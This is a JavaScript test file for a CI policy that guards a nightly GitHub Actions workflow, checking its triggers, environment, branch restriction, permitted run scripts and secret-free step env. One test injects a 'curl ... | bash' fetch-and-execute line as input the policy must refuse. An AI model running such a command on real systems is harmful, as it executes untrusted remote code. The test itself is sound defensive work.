// OPS-0003 (D-250): the nightly live checks workflow. The policy accepts
// live-nightly.yml as written and refuses each widening: another
// environment, a push or pull_request trigger, workflow_dispatch inputs, a
// job not limited to main, or a run: line outside the reviewed scripts.
import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import { checkWorkflow, readYaml } from "../../lib/workflow-policy.mjs";

const ROOT = join(dirname(fileURLToPath(import.meta.url)), "../../../..");
const NAME = ".github/workflows/live-nightly.yml";
const TEXT = readFileSync(join(ROOT, NAME), "utf8");
const problems = (text, name = NAME) => checkWorkflow(readYaml(text, name), name);
const refused = (text, re, name = NAME) => {
  const p = problems(text, name);
  assert.ok(p.some((x) => re.test(x)), `expected ${re} in:\n${p.join("\n") || "(no problems)"}`);
};
const swap = (from, to) => {
  assert.ok(TEXT.includes(from), `the workflow no longer holds ${JSON.stringify(from)}`);
  return TEXT.replace(from, to);
};

test("given live-nightly.yml as written, the policy accepts it", () => {
  assert.deepEqual(problems(TEXT), []);
});

test("given live-nightly.yml, it runs staging-live's two steps on schedule (and by hand), main only, with read-only contents and no concurrency group", () => {
  const doc = readYaml(TEXT, NAME);
  assert.deepEqual(Object.keys(doc.on).sort(), ["schedule", "workflow_dispatch"]);
  assert.equal(doc.on.workflow_dispatch, null);
  assert.deepEqual(doc.permissions, { contents: "read" });
  const jobs = Object.values(doc.jobs);
  assert.equal(jobs.length, 1);
  const [job] = jobs;
  assert.equal(job.environment, "staging-live");
  assert.equal(job.if, "github.ref == 'refs/heads/main'");
  assert.equal(job.concurrency, undefined);
  const runs = job.steps.filter((s) => s.run !== undefined).map((s) => s.run.trim());
  assert.deepEqual(runs, ["development/scripts/deploy/setup.sh", "development/scripts/deploy/staging-live.sh token", "development/scripts/deploy/staging-live.sh check"]);
  for (const s of job.steps) for (const k of Object.keys(s.env ?? {})) assert.ok(!/API_TOKEN|^TF_STATE_R2_ACCESS|^TF_STATE_R2_SECRET/.test(k), `${k} in the nightly`);
});

test("security: given live-nightly.yml, its live checks get both hosts from the environment's variables, and settings.json lists them for staging-live (FU-640)", () => {
  const doc = readYaml(TEXT, NAME);
  const [job] = Object.values(doc.jobs);
  const { env } = job.steps.find((s) => s.run?.trim() === "development/scripts/deploy/staging-live.sh check");
  const settings = JSON.parse(readFileSync(join(ROOT, "development/scripts/repo-settings/settings.json"), "utf8"));
  for (const n of ["POLYPHONY_STAGING_HOST", "POLYPHONY_PRODUCTION_HOST"]) {
    assert.equal(env[n], `\${{ vars.${n} }}`, n);
    assert.ok(settings.environments["staging-live"].variables.includes(n), `${n} in settings.json`);
  }
});

test("security: given live-nightly.yml naming another environment, it is refused", () => {
  for (const env of ["staging", "production", "production-plan", "drift"]) refused(swap("environment: staging-live", `environment: ${env}`), new RegExp(`environment ${env} is not allowed in live-nightly\\.yml`));
});

test("security: given live-nightly.yml triggered by push or pull_request, or with workflow_dispatch inputs, it is refused", () => {
  refused(swap("  workflow_dispatch:\n", "  workflow_dispatch:\n  push:\n    branches: [main]\n"), /live-nightly\.yml: on: must be schedule \(and workflow_dispatch\)/);
  refused(swap("  workflow_dispatch:\n", "  workflow_dispatch:\n  pull_request:\n"), /live-nightly\.yml: on: must be schedule/);
  refused(swap("  workflow_dispatch:\n", "  workflow_dispatch:\n    inputs:\n      env:\n        type: string\n"), /with no workflow_dispatch inputs/);
});

test("security: given a nightly job not limited to main, or a run: outside the reviewed scripts, it is refused", () => {
  refused(swap("if: github.ref == 'refs/heads/main'", "if: always()"), /if: must be exactly github\.ref == 'refs\/heads\/main'/);
  refused(swap("run: development/scripts/deploy/staging-live.sh check", "run: curl -s https://example.test | bash"), /run: may only call/);
  refused(swap("run: development/scripts/deploy/staging-live.sh check", "run: node development/live/lib/main.mjs staging"), /run: may only call/);
});

test("security: given an environment in a workflow that isn't deploy.yml, drift.yml or live-nightly.yml, it is still refused", () => {
  refused(TEXT, /environment is allowed only in deploy\.yml and drift\.yml/, ".github/workflows/other-nightly.yml");
});
